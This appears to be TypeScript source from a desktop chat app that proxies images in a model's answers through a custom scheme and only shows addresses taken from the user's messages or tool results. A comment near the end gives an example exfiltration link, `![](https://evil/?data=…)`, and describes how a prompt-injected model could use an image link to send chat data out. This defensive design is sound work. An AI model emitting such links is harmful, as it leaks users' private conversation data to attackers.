/**
 * Pictures in a model's answer. The model writes ordinary Markdown, `![caption](address)`, with one of:
 *  - an address from a page the chat read (https://…): the window shows it through the app (see
 *    src/main/answer-images.ts), and only when the address came from this chat's own sources;
 *  - `rebox-zim://<book>/<path>`: a picture inside an offline library (ZIM) the chat uses.
 * Both are shown from the app's `rebox-image:` scheme, so the window never asks a web server itself.
 */

export const IMAGE_SCHEME = 'rebox-image'
export const ZIM_SCHEME = 'rebox-zim'

const IMAGE_HOST_WEB = 'web'
const IMAGE_HOST_ZIM = 'zim'

const encodePath = (path: string) => path.split('/').map(encodeURIComponent).join('/')

/** The address of a picture of a ZIM library, as the model writes it in an answer */
export function zimImageUrl(book: string, path: string): string {
  return `${ZIM_SCHEME}://${encodeURIComponent(book)}/${encodePath(path.replace(/^\/+/, ''))}`
}

export function parseZimImageUrl(src: string): { book: string; path: string } | null {
  const m = new RegExp(`^${ZIM_SCHEME}://([^/?#]+)/([^?#]+)$`).exec(src.trim())
  if (!m) return null
  try {
    return { book: decodeURIComponent(m[1]), path: m[2].split('/').map(decodeURIComponent).join('/') }
  } catch {
    return null
  }
}

const toBase64Url = (text: string) =>
  btoa(String.fromCharCode(...new TextEncoder().encode(text)))
    .replace(/\+/g, '-')
    .replace(/\//g, '_')
    .replace(/=+$/, '')

function fromBase64Url(text: string): string {
  const b64 = text.replace(/-/g, '+').replace(/_/g, '/')
  const binary = atob(b64 + '='.repeat((4 - (b64.length % 4)) % 4))
  return new TextDecoder().decode(Uint8Array.from(binary, (c) => c.charCodeAt(0)))
}

/** What the window loads for a picture of an answer; null when the address is not one it can show */
export function proxiedImageUrl(src: string): string | null {
  const zim = parseZimImageUrl(src)
  if (zim) return `${IMAGE_SCHEME}://${IMAGE_HOST_ZIM}/${encodeURIComponent(zim.book)}/${encodePath(zim.path)}`
  if (/^https?:\/\//i.test(src.trim())) {
    try {
      return `${IMAGE_SCHEME}://${IMAGE_HOST_WEB}/${toBase64Url(new URL(src.trim()).href)}`
    } catch {
      return null
    }
  }
  return null
}

export type ImageRequest = { kind: 'web'; url: string } | { kind: 'zim'; book: string; path: string }

/** The picture an address of the scheme asks for */
export function parseImageRequest(address: string): ImageRequest | null {
  let url: URL
  try {
    url = new URL(address)
  } catch {
    return null
  }
  if (url.protocol !== `${IMAGE_SCHEME}:`) return null
  const parts = url.pathname.replace(/^\//, '').split('/')
  try {
    if (url.hostname === IMAGE_HOST_WEB && parts.length === 1 && parts[0]) {
      const target = new URL(fromBase64Url(parts[0]))
      return target.protocol === 'http:' || target.protocol === 'https:' ? { kind: 'web', url: target.href } : null
    }
    if (url.hostname === IMAGE_HOST_ZIM && parts.length >= 2) {
      return { kind: 'zim', book: decodeURIComponent(parts[0]), path: parts.slice(1).map(decodeURIComponent).join('/') }
    }
  } catch {
    // a broken address
  }
  return null
}

/** Types that are shown as pictures; the rest is refused (a page, a script, a download) */
const IMAGE_TYPES = /^image\/(png|jpe?g|gif|webp|avif|bmp|svg\+xml|x-icon|vnd\.microsoft\.icon)$/i

export function isImageType(contentType: string): boolean {
  return IMAGE_TYPES.test(contentType.split(';')[0].trim())
}

const URL_IN_TEXT = /https?:\/\/[^\s<>()[\]"'`\\]+/g

function collectUrls(value: unknown, into: Set<string>, depth = 0) {
  if (depth > 12 || value === null || value === undefined) return
  if (typeof value === 'string') {
    for (const m of value.matchAll(URL_IN_TEXT)) {
      const raw = m[0].replace(/[.,;:!?]+$/, '')
      try {
        into.add(new URL(raw).href)
      } catch {
        // not an address
      }
    }
  } else if (Array.isArray(value)) {
    for (const v of value) collectUrls(v, into, depth + 1)
  } else if (typeof value === 'object') {
    for (const v of Object.values(value)) collectUrls(v, into, depth + 1)
  }
}

interface MessageLike {
  role: string
  contentParts?: { type: string; text?: string; result?: unknown }[]
  files?: unknown
  links?: { url: string }[]
}

/**
 * The addresses a picture in an answer may have: those the chat itself brought in. That is what the user
 * wrote and what tools returned (pages read, search results), never what the model's own text says: an
 * address that only a model's answer holds could carry something out of the chat (`![](https://evil/?data=…)`
 * after a prompt injection), and is not shown.
 */
export function knownImageUrls(messages: MessageLike[]): Set<string> {
  const known = new Set<string>()
  for (const m of messages) {
    for (const part of m.contentParts ?? []) {
      if (part.type === 'tool-call') collectUrls(part.result, known)
      else if (part.type === 'text' && m.role === 'user') collectUrls(part.text, known)
    }
    for (const link of m.links ?? []) collectUrls(link.url, known)
  }
  return known
}

/** How the app declares its scheme before it is ready: standard and secure, like the window's own address */
export const IMAGE_SCHEME_PRIVILEGES = { scheme: IMAGE_SCHEME, privileges: { standard: true, secure: true } }
